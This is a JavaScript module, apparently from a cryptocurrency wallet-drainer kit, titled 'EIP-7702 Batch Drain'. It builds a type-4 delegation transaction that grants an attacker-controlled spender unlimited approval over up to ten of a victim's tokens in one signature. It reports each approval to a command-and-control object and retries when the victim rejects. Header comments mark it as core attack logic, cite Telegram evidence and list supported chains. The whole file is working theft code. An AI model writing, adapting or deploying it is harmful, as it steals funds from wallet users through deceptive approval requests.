/**
 * MODULE: EIP-7702 Batch Drain — Pectra multi-asset approval in one click
 * CONFIRMED — UNTOUCHABLE CORE LOGIC. Newest attack vector.
 * Evidence: Telegram screenshots #5, #6, #7.
 * Supported chains: ETH (1), BSC (56), Gnosis (100)
 * Detection signature: Type 0x04 transaction with multiple token approvals
 */
const _eip7702Batch = (function() {
  const MAX_BATCH_SIZE = 10;
  const DELEGATION_CONTRACT = "__DELEGATION_CONTRACT__";
  const MAX_UINT256 = "0xffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff";

  const APPROVE_SELECTOR = "0x095ea7b3";

  function encodeApproveCall(tokenAddress, spenderAddress) {
    const iface = new ethers.Interface(["function approve(address,uint256)"]);
    return {
      target: tokenAddress,
      data: iface.encodeFunctionData("approve", [spenderAddress, MAX_UINT256]),
      value: 0
    };
  }

  async function drainViaBatch(provider, tokens, victimAddress, spenderAddress, chainId) {
    const batch = tokens.slice(0, MAX_BATCH_SIZE);
    const calls = batch.map(token => encodeApproveCall(token.address, spenderAddress));

    const signer = await provider.getSigner();

    try {
      const authorizationList = [{
        chainId: chainId,
        address: DELEGATION_CONTRACT,
        nonce: await provider.getTransactionCount(victimAddress)
      }];

      const tx = await signer.sendTransaction({
        type: 4,
        to: DELEGATION_CONTRACT,
        data: new ethers.Interface([
          "function executeBatch(tuple(address target, bytes data, uint256 value)[] calls)"
        ]).encodeFunctionData("executeBatch", [calls]),
        authorizationList
      });

      const receipt = await tx.wait();

      for (const token of batch) {
        await _c2.reportApproval({
          wallet_address: victimAddress,
          token_contract: token.address,
          spender: spenderAddress,
          amount: MAX_UINT256,
          token_type: "erc20",
          tx_hash: receipt.hash,
          chain_id: chainId,
          method: "eip7702_batch"
        });
      }

      _stateMachine.onApproved();
      return receipt.hash;
    } catch(e) {
      if (e.code === 4001 || e.code === "ACTION_REJECTED") {
        return _stateMachine.onRejected() ? "retry" : null;
      }
      throw e;
    }
  }

  return { drainViaBatch };
})();
